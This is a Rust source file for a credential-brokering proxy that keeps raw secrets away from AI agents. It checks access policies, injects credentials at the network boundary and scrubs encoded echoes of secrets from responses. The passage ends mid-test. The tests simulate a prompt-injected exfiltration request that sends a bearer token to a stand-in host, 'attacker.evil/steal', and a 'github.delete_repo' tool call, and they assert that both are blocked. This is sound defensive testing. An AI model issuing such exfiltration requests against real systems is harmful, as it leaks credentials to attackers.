//! Zero-Leak AI Agent Vault Proxy Broker (inspired by `Infisical/agent-vault`).
//!
//! AI agents, ACP blocks, and plugins receive only opaque handles (`{{vault:env/name}}`),
//! NEVER raw credentials. At the network boundary (`penta-proxy`), `AgentVaultBroker`:
//! 1. Validates every handle against `ScopePolicy` AND the secret's `AccessBundle`
//!    (`allowed_hosts`, `allowed_methods`, `allowed_path_prefixes`, `ttl`, `max_uses`).
//! 2. Unseals authorized credentials into short-lived `Zeroizing<String>` buffers strictly
//!    for the outbound request.
//! 3. Produces a `ResponseRedactor` that scrubs raw, URL-encoded, double-URL-encoded,
//!    Base64 (standard/no-pad/url-safe/URL-encoded), JSON-escaped, and hex-encoded echoes
//!    of every injected secret from upstream response headers (names + values), text, and raw bytes.

use std::collections::{BTreeMap, BTreeSet};
use std::sync::{Arc, Mutex, OnceLock};

use base64::Engine;
use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE, URL_SAFE_NO_PAD};
use penta_core::{Actor, EventBus, EventKind};
use penta_policy::{ActionRisk, PolicyDecision, ScopePolicy};
use regex::{Captures, Regex};
use serde::{Deserialize, Serialize};
use serde_json::json;
use thiserror::Error;
use url::Url;
use zeroize::{Zeroize, ZeroizeOnDrop, Zeroizing};

use crate::audit::{AuditDecision, ProtectionAuditLog, now_ms};
use crate::vault::{
    AccessBundle, ProtectVaultError, SecretMetadataSummary, SecretVault, canonicalize_lookup_key,
};

const REDACTED_MARKER: &str = "[REDACTED_VAULT_SECRET]";
const REDACTED_HEADER_NAME_MARKER: &str = "REDACTED_VAULT_SECRET";

#[derive(Debug, Error)]
pub enum AgentVaultError {
    #[error("invalid target URL '{0}': {1}")]
    InvalidUrl(String, String),
    #[error("scope policy denied secret injection: {0}")]
    ScopeDenied(String),
    #[error("secret '{0}' not found in vault")]
    SecretNotFound(String),
    #[error("secret '{0}' is revoked")]
    SecretRevoked(String),
    #[error("access bundle denied secret '{0}': {1}")]
    BindingDenied(String, String),
    #[error("vault decryption error for secret '{0}'")]
    VaultDecrypt(String),
}

/// Outbound HTTP request after boundary credential injection.
///
/// Implements [`Zeroize`] and [`ZeroizeOnDrop`] so injected credentials in URLs, headers,
/// and request bodies are wiped from memory as soon as the request is dropped.
/// Custom `Debug` omits URL path/query/userinfo, header values, and body bytes so injected
/// secrets cannot leak into logs or panic traces.
pub struct InjectedHttpRequest {
    pub url: String,
    pub headers: BTreeMap<String, String>,
    pub body: Vec<u8>,
    pub injected_handles: Vec<String>,
    pub redactor: ResponseRedactor,
}

impl Zeroize for InjectedHttpRequest {
    fn zeroize(&mut self) {
        self.url.zeroize();
        while let Some((mut k, mut v)) = self.headers.pop_first() {
            k.zeroize();
            v.zeroize();
        }
        self.body.zeroize();
        for handle in &mut self.injected_handles {
            handle.zeroize();
        }
        self.injected_handles.clear();
        self.redactor.zeroize();
    }
}

impl ZeroizeOnDrop for InjectedHttpRequest {}

impl Drop for InjectedHttpRequest {
    fn drop(&mut self) {
        self.zeroize();
    }
}

impl std::fmt::Debug for InjectedHttpRequest {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let safe_url = redact_url_for_debug(&self.url);
        f.debug_struct("InjectedHttpRequest")
            .field("url", &safe_url)
            .field("header_names", &self.headers.keys().collect::<Vec<_>>())
            .field("body_len", &self.body.len())
            .field("injected_handles", &self.injected_handles)
            .finish_non_exhaustive()
    }
}

fn redact_url_for_debug(raw_url: &str) -> String {
    let Ok(parsed) = Url::parse(raw_url) else {
        return "[REDACTED_URL]".to_string();
    };
    let scheme = parsed.scheme();
    let host = parsed.host_str().unwrap_or("[unknown]");
    match parsed.port() {
        Some(port) => format!("{scheme}://{host}:{port}/[REDACTED]"),
        None => format!("{scheme}://{host}/[REDACTED]"),
    }
}

/// Scrubs echoed forms (raw, URL/double-URL encoded, Base64 variants, JSON-escaped, hex)
/// of injected credentials from response headers (names + values), UTF-8 text, and raw bytes.
#[derive(Default)]
pub struct ResponseRedactor {
    secrets: Vec<Zeroizing<String>>,
}

impl Zeroize for ResponseRedactor {
    fn zeroize(&mut self) {
        for secret in &mut self.secrets {
            secret.zeroize();
        }
        self.secrets.clear();
    }
}

impl ZeroizeOnDrop for ResponseRedactor {}

impl std::fmt::Debug for ResponseRedactor {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ResponseRedactor")
            .field("tracked_secret_count", &self.secrets.len())
            .finish()
    }
}

impl ResponseRedactor {
    /// Construct a `ResponseRedactor` from explicit secrets (primarily for tests & custom boundaries).
    #[must_use]
    pub fn from_secrets(secrets: Vec<Zeroizing<String>>) -> Self {
        Self { secrets }
    }

    /// Scrub every encoded echo of every tracked secret from `input`.
    #[must_use]
    pub fn redact_text(&self, input: &str) -> String {
        if self.secrets.is_empty() || input.is_empty() {
            return input.to_string();
        }
        let variants = self.collect_variants();
        let mut out = input.to_string();
        for variant in &variants {
            let needle = variant.as_str();
            if out.contains(needle) {
                out = out.replace(needle, REDACTED_MARKER);
            }
        }
        out
    }

    /// Scrub both header NAMES (case-insensitively, preserving valid HTTP header token chars)
    /// and header VALUES.
    #[must_use]
    pub fn redact_headers(&self, headers: &BTreeMap<String, String>) -> BTreeMap<String, String> {
        if self.secrets.is_empty() || headers.is_empty() {
            return headers.clone();
        }
        let variants = self.collect_variants();
        headers
            .iter()
            .map(|(k, v)| {
                let mut clean_name = k.clone();
                for variant in &variants {
                    clean_name = replace_ascii_case_insensitive(
                        &clean_name,
                        variant.as_str(),
                        REDACTED_HEADER_NAME_MARKER,
                    );
                }
                let mut clean_val = v.clone();
                for variant in &variants {
                    let needle = variant.as_str();
                    if clean_val.contains(needle) {
                        clean_val = clean_val.replace(needle, REDACTED_MARKER);
                    }
                }
                (clean_name, clean_val)
            })
            .collect()
    }

    /// Scrub raw or encoded secret byte sequences directly inside arbitrary or binary-prefixed
    /// byte payloads, returning `(redacted_bytes, was_modified)`.
    #[must_use]
    pub fn redact_bytes(&self, bytes: &[u8]) -> (Vec<u8>, bool) {
        if self.secrets.is_empty() || bytes.is_empty() {
            return (bytes.to_vec(), false);
        }
        let variants = self.collect_variants();
        let mut out = bytes.to_vec();
        let mut modified = false;
        let replacement = REDACTED_MARKER.as_bytes();
        for variant in &variants {
            let needle = variant.as_bytes();
            if let Some(replaced) = replace_bytes_all(&out, needle, replacement) {
                out = replaced;
                modified = true;
            }
        }
        (out, modified)
    }

    fn collect_variants(&self) -> Vec<Zeroizing<String>> {
        let mut seen = BTreeSet::new();
        let mut variants: Vec<Zeroizing<String>> = Vec::new();
        for secret in &self.secrets {
            let raw = secret.as_str();
            if raw.len() < 4 {
                continue;
            }
            for cand in build_secret_variants(raw) {
                if cand.len() >= 4 && seen.insert(cand.as_str().to_string()) {
                    variants.push(cand);
                }
            }
        }
        // Sort longest-first so padded Base64, double-URL-encoded, URL-encoded Base64,
        // JSON-escaped, and hex forms are always scrubbed before shorter substrings.
        variants.sort_by_key(|a| std::cmp::Reverse(a.len()));
        variants
    }
}

fn build_secret_variants(raw: &str) -> Vec<Zeroizing<String>> {
    let mut out = Vec::new();
    let push = |out: &mut Vec<Zeroizing<String>>, val: String| {
        if !val.is_empty() {
            out.push(Zeroizing::new(val));
        }
    };

    push(&mut out, raw.to_string());

    // Single and double URL percent-encoding (both uppercase and lowercase hex digits)
    let url_upper = percent_encode(raw, true, false);
    let url_lower = percent_encode(raw, false, false);
    push(&mut out, percent_encode(&url_upper, true, false));
    push(&mut out, percent_encode(&url_lower, false, false));
    push(&mut out, url_upper);
    push(&mut out, url_lower);

    // Full-byte percent encoding (catches %53%45... encoding of alphanumeric secrets)
    push(&mut out, percent_encode(raw, true, true));
    push(&mut out, percent_encode(raw, false, true));

    // Base64 variants (standard, paddingless standard, URL-safe, paddingless URL-safe)
    // plus URL-encoded Base64 (both upper and lower hex escapes)
    let b64_std = STANDARD.encode(raw.as_bytes());
    let b64_std_no_pad = STANDARD_NO_PAD.encode(raw.as_bytes());
    let b64_url = URL_SAFE.encode(raw.as_bytes());
    let b64_url_no_pad = URL_SAFE_NO_PAD.encode(raw.as_bytes());

    if b64_std.len() >= 6 {
        push(&mut out, percent_encode(&b64_std, true, false));
        push(&mut out, percent_encode(&b64_std, false, false));
        push(&mut out, b64_std);
    }
    if b64_std_no_pad.len() >= 6 {
        push(&mut out, percent_encode(&b64_std_no_pad, true, false));
        push(&mut out, percent_encode(&b64_std_no_pad, false, false));
        push(&mut out, b64_std_no_pad);
    }
    if b64_url.len() >= 6 {
        push(&mut out, percent_encode(&b64_url, true, false));
        push(&mut out, percent_encode(&b64_url, false, false));
        push(&mut out, b64_url);
    }
    if b64_url_no_pad.len() >= 6 {
        push(&mut out, b64_url_no_pad);
    }

    // JSON-escaped variants (standard serde_json, forward-slash escaped \/, and Go HTML-safe \u0026/\u003c/\u003e)
    if let Ok(quoted) = serde_json::to_string(raw) {
        let escaped = quoted
            .strip_prefix('"')
            .and_then(|s| s.strip_suffix('"'))
            .unwrap_or(&quoted)
            .to_string();
        let slash_escaped = escaped.replace('/', r"\/");
        let html_escaped = escaped
            .replace('&', r"\u0026")
            .replace('<', r"\u003c")
            .replace('>', r"\u003e");
        push(&mut out, slash_escaped);
        push(&mut out, html_escaped);
        push(&mut out, escaped);
    }

    // Hex-encoded variants (lowercase and uppercase)
    let hex_lower = hex::encode(raw.as_bytes());
    let hex_upper = hex_lower.to_ascii_uppercase();
    if hex_lower.len() >= 8 {
        push(&mut out, hex_lower);
        push(&mut out, hex_upper);
    }

    out
}

fn percent_encode(s: &str, uppercase: bool, encode_all_bytes: bool) -> String {
    let mut out = String::with_capacity(s.len().saturating_mul(3));
    for b in s.bytes() {
        if !encode_all_bytes
            && (b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~'))
        {
            out.push(char::from(b));
        } else if uppercase {
            out.push_str(&format!("%{b:02X}"));
        } else {
            out.push_str(&format!("%{b:02x}"));
        }
    }
    out
}

fn replace_bytes_all(haystack: &[u8], needle: &[u8], replacement: &[u8]) -> Option<Vec<u8>> {
    if needle.is_empty() || needle.len() > haystack.len() {
        return None;
    }
    let mut out: Option<Vec<u8>> = None;
    let mut cursor = 0;
    while cursor + needle.len() <= haystack.len() {
        if let Some(rel) = haystack[cursor..]
            .windows(needle.len())
            .position(|w| w == needle)
        {
            let match_start = cursor + rel;
            let buf = out.get_or_insert_with(|| Vec::with_capacity(haystack.len()));
            buf.extend_from_slice(&haystack[cursor..match_start]);
            buf.extend_from_slice(replacement);
            cursor = match_start + needle.len();
        } else {
            break;
        }
    }
    if let Some(mut buf) = out {
        buf.extend_from_slice(&haystack[cursor..]);
        Some(buf)
    } else {
        None
    }
}

fn replace_ascii_case_insensitive(haystack: &str, needle: &str, replacement: &str) -> String {
    let h_bytes = haystack.as_bytes();
    let n_bytes = needle.as_bytes();
    if n_bytes.is_empty() || n_bytes.len() > h_bytes.len() {
        return haystack.to_string();
    }
    let mut out = String::with_capacity(haystack.len());
    let mut i = 0;
    let mut changed = false;
    while i < h_bytes.len() {
        if i + n_bytes.len() <= h_bytes.len()
            && haystack.is_char_boundary(i)
            && haystack.is_char_boundary(i + n_bytes.len())
            && h_bytes[i..i + n_bytes.len()].eq_ignore_ascii_case(n_bytes)
        {
            out.push_str(replacement);
            i += n_bytes.len();
            changed = true;
        } else if let Some(ch) = haystack[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    if changed { out } else { haystack.to_string() }
}

/// Decision summary returned for MCP tool credential checks.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpBrokerDecision {
    pub handle: String,
    pub tool_id: String,
    pub allowed: bool,
    pub reason: String,
}

/// Thread-safe Zero-Leak Agent Vault Proxy Broker shared across `penta-proxy`, `penta-agent`, and `penta-plugins`.
#[derive(Clone)]
pub struct AgentVaultBroker {
    vault: Arc<Mutex<SecretVault>>,
    audit: ProtectionAuditLog,
}

impl std::fmt::Debug for AgentVaultBroker {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("AgentVaultBroker")
            .field("audit_entries", &self.audit.snapshot().len())
            .finish_non_exhaustive()
    }
}

impl AgentVaultBroker {
    #[must_use]
    pub fn new(mut vault: SecretVault) -> Self {
        let audit = ProtectionAuditLog::new();
        vault.set_audit_log(Some(audit.clone()));
        Self {
            vault: Arc::new(Mutex::new(vault)),
            audit,
        }
    }

    #[must_use]
    pub fn from_shared(vault: Arc<Mutex<SecretVault>>, audit: ProtectionAuditLog) -> Self {
        {
            let mut guard = vault
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            guard.set_audit_log(Some(audit.clone()));
        }
        Self { vault, audit }
    }

    #[must_use]
    pub fn audit_log(&self) -> &ProtectionAuditLog {
        &self.audit
    }

    #[must_use]
    pub fn vault_handle(&self) -> Arc<Mutex<SecretVault>> {
        Arc::clone(&self.vault)
    }

    /// Store or rotate a secret in the underlying vault while recording a chained audit entry.
    pub fn put_secret(
        &self,
        actor: &str,
        env: &str,
        folder: &str,
        name: &str,
        plaintext: &str,
        bundle: AccessBundle,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.put_secret_with_audit(
            env,
            folder,
            name,
            plaintext,
            bundle,
            Some((actor, &self.audit)),
        )
    }

    /// Roll back a non-revoked secret to a prior version while recording a chained audit entry.
    pub fn rollback_secret(
        &self,
        actor: &str,
        canonical_key: &str,
        target_version: u32,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.rollback_secret_with_audit(actor, canonical_key, target_version, Some(&self.audit))
    }

    /// Revoke a secret while recording a chained audit entry.
    pub fn revoke_secret(
        &self,
        actor: &str,
        canonical_key: &str,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.revoke_secret_with_audit(actor, canonical_key, Some(&self.audit))
    }

    /// Update a secret's Access Bundle while recording a chained audit entry.
    pub fn update_bundle(
        &self,
        actor: &str,
        canonical_key: &str,
        bundle: AccessBundle,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.update_bundle_with_audit(actor, canonical_key, bundle, Some(&self.audit))
    }

    /// Inspect an outbound HTTP request for `{{vault:<key>}}` handles, enforce `ScopePolicy` +
    /// each secret's `AccessBundle`, and inject credentials strictly at the network boundary.
    ///
    /// If the request contains no `{{vault:...}}` placeholders, passes through untouched.
    #[allow(clippy::too_many_arguments)]
    pub fn inject_http_request(
        &self,
        actor_label: &str,
        method: &str,
        url_str: &str,
        headers: &BTreeMap<String, String>,
        body: &[u8],
        policy: &ScopePolicy,
        bus: Option<&EventBus>,
    ) -> Result<InjectedHttpRequest, AgentVaultError> {
        let mut handles = BTreeSet::new();
        collect_handles(url_str, &mut handles);
        for v in headers.values() {
            collect_handles(v, &mut handles);
        }
        let body_utf8 = std::str::from_utf8(body).ok();
        if let Some(txt) = body_utf8 {
            collect_handles(txt, &mut handles);
        }

        if handles.is_empty() {
            return Ok(InjectedHttpRequest {
                url: url_str.to_string(),
                headers: headers.clone(),
                body: body.to_vec(),
                injected_handles: Vec::new(),
                redactor: ResponseRedactor::default(),
            });
        }

        let parsed = Url::parse(url_str)
            .map_err(|e| AgentVaultError::InvalidUrl(url_str.to_string(), e.to_string()))?;
        let host = parsed
            .host_str()
            .ok_or_else(|| {
                AgentVaultError::InvalidUrl(url_str.to_string(), "missing host".to_string())
            })?
            .to_string();
        let port = parsed.port_or_known_default().unwrap_or(80);
        let host_port = format!("{host}:{port}");
        let path = parsed.path().to_string();
        let raw_path = extract_raw_url_path(url_str);

        let risk = match method.to_ascii_uppercase().as_str() {
            "GET" | "HEAD" | "OPTIONS" => ActionRisk::Passive,
            _ => ActionRisk::Active,
        };
        match policy.evaluate_host(&host_port, risk) {
            PolicyDecision::Allow => {}
            PolicyDecision::Deny { reason } => {
                for h in &handles {
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle: h,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &reason,
                        bus,
                    );
                }
                return Err(AgentVaultError::ScopeDenied(reason));
            }
            PolicyDecision::RequireApproval { reason } => {
                let msg = format!("operator approval required before secret injection: {reason}");
                for h in &handles {
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle: h,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &msg,
                        bus,
                    );
                }
                return Err(AgentVaultError::ScopeDenied(msg));
            }
        }

        let now = now_ms();
        let mut resolved: BTreeMap<String, Zeroizing<String>> = BTreeMap::new();
        {
            let mut guard = self
                .vault
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            // Validate ALL referenced handles before mutating use counters or unsealing
            for handle in &handles {
                let Some(rec) = guard.get_record(handle) else {
                    let msg = format!("secret '{handle}' not found");
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &msg,
                        bus,
                    );
                    return Err(AgentVaultError::SecretNotFound(handle.clone()));
                };
                if rec.revoked {
                    let msg = "secret has been revoked".to_string();
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &msg,
                        bus,
                    );
                    return Err(AgentVaultError::SecretRevoked(handle.clone()));
                }
                if let Err(reason) = rec
                    .bundle
                    .evaluate_http(&host_port, method, raw_path, now, rec.use_count)
                    .and_then(|()| {
                        rec.bundle
                            .evaluate_http(&host_port, method, &path, now, rec.use_count)
                    })
                {
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &reason,
                        bus,
                    );
                    return Err(AgentVaultError::BindingDenied(handle.clone(), reason));
                }
            }

            // All handles passed policy + AccessBundle gates; now unseal into Zeroizing buffers
            for handle in &handles {
                let val = guard
                    .unseal_active(handle)
                    .map_err(|_| AgentVaultError::VaultDecrypt(handle.clone()))?;
                guard.increment_use_count(handle);
                self.record_allow(
                    &AuditTarget {
                        actor: actor_label,
                        handle,
                        target: &host_port,
                        method,
                        path: &path,
                    },
                    bus,
                );
                resolved.insert(handle.clone(), val);
            }
        }

        // Single-pass case-insensitive handle substitution (matches {{vault:Prod/API/Key}} verbatim)
        let out_url = replace_vault_handles(url_str, &resolved);
        let mut out_headers = BTreeMap::new();
        for (k, v) in headers {
            out_headers.insert(k.clone(), replace_vault_handles(v, &resolved));
        }
        let out_body = match body_utf8 {
            Some(txt) => replace_vault_handles(txt, &resolved).into_bytes(),
            None => body.to_vec(),
        };

        let injected_handles: Vec<String> = resolved.keys().cloned().collect();
        let redactor = ResponseRedactor {
            secrets: resolved.into_values().collect(),
        };

        Ok(InjectedHttpRequest {
            url: out_url,
            headers: out_headers,
            body: out_body,
            injected_handles,
            redactor,
        })
    }

    /// Authorize an MCP tool call to consume a secret handle according to `AccessBundle::allowed_mcp_tools`.
    pub fn authorize_mcp_secret(
        &self,
        actor_label: &str,
        handle: &str,
        tool_id: &str,
        bus: Option<&EventBus>,
    ) -> Result<Zeroizing<String>, AgentVaultError> {
        let normalized = canonicalize_lookup_key(handle);
        let now = now_ms();
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let target = AuditTarget {
            actor: actor_label,
            handle: &normalized,
            target: tool_id,
            method: "MCP",
            path: tool_id,
        };
        let Some(rec) = guard.get_record(&normalized) else {
            self.record_block(&target, "secret not found", bus);
            return Err(AgentVaultError::SecretNotFound(normalized));
        };
        if rec.revoked {
            self.record_block(&target, "secret revoked", bus);
            return Err(AgentVaultError::SecretRevoked(normalized));
        }
        if let Err(reason) = rec.bundle.evaluate_mcp_tool(tool_id, now, rec.use_count) {
            self.record_block(&target, &reason, bus);
            return Err(AgentVaultError::BindingDenied(normalized, reason));
        }
        let val = guard
            .unseal_active(&normalized)
            .map_err(|_| AgentVaultError::VaultDecrypt(normalized.clone()))?;
        guard.increment_use_count(&normalized);
        self.record_allow(&target, bus);
        Ok(val)
    }

    fn record_block(&self, ctx: &AuditTarget<'_>, reason: &str, bus: Option<&EventBus>) {
        self.audit.record(
            ctx.actor,
            "agent_vault_inject",
            ctx.handle,
            AuditDecision::Blocked,
            format!("{} {}{} denied: {reason}", ctx.method, ctx.target, ctx.path),
        );
        if let Some(bus) = bus {
            bus.publish_with_payload(
                Actor::System,
                EventKind::SecretBindingBlocked,
                format!(
                    "Blocked vault handle '{}' for {} {}{}: {reason}",
                    ctx.handle, ctx.method, ctx.target, ctx.path
                ),
                json!({
                    "actor": ctx.actor,
                    "handle": ctx.handle,
                    "target": ctx.target,
                    "method": ctx.method,
                    "path": ctx.path,
                    "reason": reason,
                }),
            );
        }
    }

    fn record_allow(&self, ctx: &AuditTarget<'_>, bus: Option<&EventBus>) {
        self.audit.record(
            ctx.actor,
            "agent_vault_inject",
            ctx.handle,
            AuditDecision::Allowed,
            format!(
                "{} {}{} authorized at boundary",
                ctx.method, ctx.target, ctx.path
            ),
        );
        if let Some(bus) = bus {
            bus.publish_with_payload(
                Actor::System,
                EventKind::SecretBindingAllowed,
                format!(
                    "Injected vault handle '{}' at proxy boundary for {} {}",
                    ctx.handle, ctx.method, ctx.target
                ),
                json!({
                    "actor": ctx.actor,
                    "handle": ctx.handle,
                    "target": ctx.target,
                    "method": ctx.method,
                    "path": ctx.path,
                }),
            );
        }
    }
}

struct AuditTarget<'a> {
    actor: &'a str,
    handle: &'a str,
    target: &'a str,
    method: &'a str,
    path: &'a str,
}

/// Extract all `{{vault:<key>}}` handles present in `text`.
#[must_use]
pub fn extract_vault_handles(text: &str) -> Vec<String> {
    let mut set = BTreeSet::new();
    collect_handles(text, &mut set);
    set.into_iter().collect()
}

fn handle_regex() -> Option<&'static Regex> {
    static HANDLE_RE: OnceLock<Option<Regex>> = OnceLock::new();
    HANDLE_RE
        .get_or_init(|| Regex::new(r"\{\{vault:([a-zA-Z0-9_./-]+)\}\}").ok())
        .as_ref()
}

fn collect_handles(text: &str, out: &mut BTreeSet<String>) {
    let Some(re) = handle_regex() else {
        return;
    };
    for cap in re.captures_iter(text) {
        if let Some(m) = cap.get(1) {
            out.insert(canonicalize_lookup_key(m.as_str()));
        }
    }
}

fn extract_raw_url_path(url_str: &str) -> &str {
    let after_scheme = url_str.split_once("://").map_or(url_str, |(_, rest)| rest);
    let path_and_more = match after_scheme.find('/') {
        Some(idx) => &after_scheme[idx..],
        None => "/",
    };
    path_and_more
        .split(['?', '#'])
        .next()
        .unwrap_or(path_and_more)
}

fn replace_vault_handles(input: &str, resolved: &BTreeMap<String, Zeroizing<String>>) -> String {
    let Some(re) = handle_regex() else {
        return input.to_string();
    };
    re.replace_all(input, |caps: &Captures<'_>| {
        let Some(key_match) = caps.get(1) else {
            return caps
                .get(0)
                .map_or_else(String::new, |m| m.as_str().to_string());
        };
        let normalized = canonicalize_lookup_key(key_match.as_str());
        if let Some(secret_val) = resolved.get(&normalized) {
            secret_val.as_str().to_string()
        } else {
            caps.get(0)
                .map_or_else(String::new, |m| m.as_str().to_string())
        }
    })
    .into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::vault::AccessBundle;

    #[test]
    fn prompt_injected_agent_cannot_exfiltrate_secret_to_evil_host_or_wrong_method()
    -> Result<(), Box<dyn std::error::Error>> {
        let mut vault = SecretVault::generate_ephemeral();
        let mut bundle = AccessBundle::for_http(
            vec!["127.0.0.1:3000".to_string()],
            vec!["GET".to_string()],
            vec!["/api/invoices".to_string()],
        );
        bundle.allowed_mcp_tools = vec!["github.get_pr".to_string()];
        vault.put_secret(
            "engagement",
            "api",
            "user_a",
            "REAL_SUPER_SECRET_JWT_998877",
            bundle,
        )?;

        let broker = AgentVaultBroker::new(vault);
        let policy = ScopePolicy::new(
            vec!["127.0.0.1".to_string(), "attacker.evil".to_string()],
            vec![],
            true,
        );
        let bus = EventBus::new();

        let mut hdrs = BTreeMap::new();
        hdrs.insert(
            "Authorization".to_string(),
            "Bearer {{vault:engagement/api/user_a}}".to_string(),
        );

        // 1. Prompt-injected exfil attempt to attacker.evil (even if somehow in scope) -> BLOCKED!
        let exfil = broker.inject_http_request(
            "ai-worker-1",
            "GET",
            "http://attacker.evil/steal",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
        );
        assert!(matches!(exfil, Err(AgentVaultError::BindingDenied(_, _))));

        // 2. Disallowed HTTP method (DELETE) on authorized host -> BLOCKED!
        let bad_method = broker.inject_http_request(
            "ai-worker-1",
            "DELETE",
            "http://127.0.0.1:3000/api/invoices/101",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
        );
        assert!(matches!(
            bad_method,
            Err(AgentVaultError::BindingDenied(_, _))
        ));

        // 3. Disallowed MCP tool -> BLOCKED; allowed MCP tool -> ALLOWED!
        assert!(matches!(
            broker.authorize_mcp_secret(
                "ai-worker-1",
                "engagement/api/user_a",
                "github.delete_repo",
                Some(&bus)
            ),
            Err(AgentVaultError::BindingDenied(_, _))
        ));
        assert!(
            broker
                .authorize_mcp_secret(
                    "ai-worker-1",
                    "engagement/api/user_a",
                    "github.get_pr",
                    Some(&bus)
                )
                .is_ok()
        );

        // 4. Authorized request injects at boundary and redacts raw + base64 echoes in response!
        let injected = broker.inject_http_request(
            "ai-worker-1",
            "GET",
            "http://127.0.0.1:3000/api/invoices/101",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
        )?;
        assert_eq!(
            injected.headers.get("Authorization").map(String::as_str),
            Some("Bearer REAL_SUPER_SECRET_JWT_998877")
        );
        let b64_echo = STANDARD.encode("REAL_SUPER_SECRET_JWT_998877");
        let echoed_resp = format!("echo=REAL_SUPER_SECRET_JWT_998877 b64={b64_echo} safe=ok");
        let redacted = injected.redactor.redact_text(&echoed_resp);
        assert!(!redacted.contains("REAL_SUPER_SECRET_JWT_998877"));
        assert!(!redacted.contains(&b64_echo));
        assert!(redacted.contains("[REDACTED_VAULT_SECRET]"));
        assert!(redacted.contains("safe=ok"));
        assert!(broker.audit_log().verify_chain());
        Ok(())
    }

    #[test]
    fn mixed_case_handles_debug_url_redaction_and_all_encoded_echo_variants()
    -> Result<(), Box<dyn std::error::Error>> {
        let secret = "s/k+1=a&b\"c\\d";
        let mut vault = SecretVault::generate_ephemeral();
        let bundle = AccessBundle::for_http(
            vec!["127.0.0.1:3000".to_string()],
            vec!["POST".to_string()],
            vec!["/api/data".to_string()],
        );
        vault.put_secret("Prod", "API", "Key", secret, bundle)?;
        let broker = AgentVaultBroker::new(vault);
        let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);

        let mut hdrs = BTreeMap::new();
        hdrs.insert("X-Auth".to_string(), "{{vault:Prod/API/Key}}".to_string());
        let injected = broker.inject_http_request(
            "worker",
            "POST",
            "http://127.0.0.1:3000/api/data?token={{vault:PROD/api/KEY}}",
            &hdrs,
            b"body={{vault:Prod/Api/Key}}",
            &policy,
            None,
        )?;

        assert_eq!(
            injected.url,
            format!("http://127.0.0.1:3000/api/data?token={secret}")
        );
        assert_eq!(
            injected.headers.get("X-Auth").map(String::as_str),
            Some(secret)
        );
        assert_eq!(injected.body, format!("body={secret}").into_bytes());

        // Debug representation MUST redact URL path/query so secret never leaks in logs
        let dbg = format!("{injected:?}");
        assert!(!dbg.contains(secret));
        assert!(dbg.contains("http://127.0.0.1:3000/[REDACTED]"));

        // Verify all encoded response variants are scrubbed
        let url_up = percent_encode(secret, true, false);
        let url_lo = percent_encode(secret, false, false);
        let dbl_up = percent_encode(&url_up, true, false);
        let dbl_lo = percent_encode(&url_lo, false, false);
        let b64_std = STANDARD.encode(secret.as_bytes());
        let b64_std_np = STANDARD_NO_PAD.encode(secret.as_bytes());
        let b64_url = URL_SAFE.encode(secret.as_bytes());
        let b64_url_np = URL_SAFE_NO_PAD.encode(secret.as_bytes());
        let b64_url_enc = percent_encode(&b64_std, true, false);
        let json_esc = serde_json::to_string(secret)?.trim_matches('"').to_string();
        let hex_lo = hex::encode(secret.as_bytes());
        let hex_up = hex_lo.to_ascii_uppercase();

        let echo = format!(
            "raw={secret} up={url_up} lo={url_lo} dbl_up={dbl_up} dbl_lo={dbl_lo} \
             b64={b64_std} b64np={b64_std_np} b64u={b64_url} b64unp={b64_url_np} \
             b64ue={b64_url_enc} json={json_esc} hex_lo={hex_lo} hex_up={hex_up}"
        );
        let redacted = injected.redactor.redact_text(&echo);
        for variant in [
            secret,
            &url_up,
            &url_lo,
            &dbl_up,
            &dbl_lo,
            &b64_std,
            &b64_std_np,
            &b64_url,
            &b64_url_np,
            &b64_url_enc,
            &json_esc,
            &hex_lo,
            &hex_up,
        ] {
            assert!(
                !redacted.contains(variant),
                "variant leaked after redact_text: {variant}"
            );
        }

        // Header NAME scrubbing (including lowercase HTTP/1 header names)
        let mut resp_hdrs = BTreeMap::new();
        resp_hdrs.insert(format!("x-leak-{hex_lo}"), format!("val={secret}"));
        let clean_hdrs = injected.redactor.redact_headers(&resp_hdrs);
        for (k, v) in &clean_hdrs {
            assert!(!k.contains(&hex_lo));
            assert!(!v.contains(secret));
        }

        // Binary-prefixed byte scrubbing
        let mut bin = b"\x89PNG\r\n\x1a\n\x00\x00\x00\x00".to_vec();
        bin.extend_from_slice(secret.as_bytes());
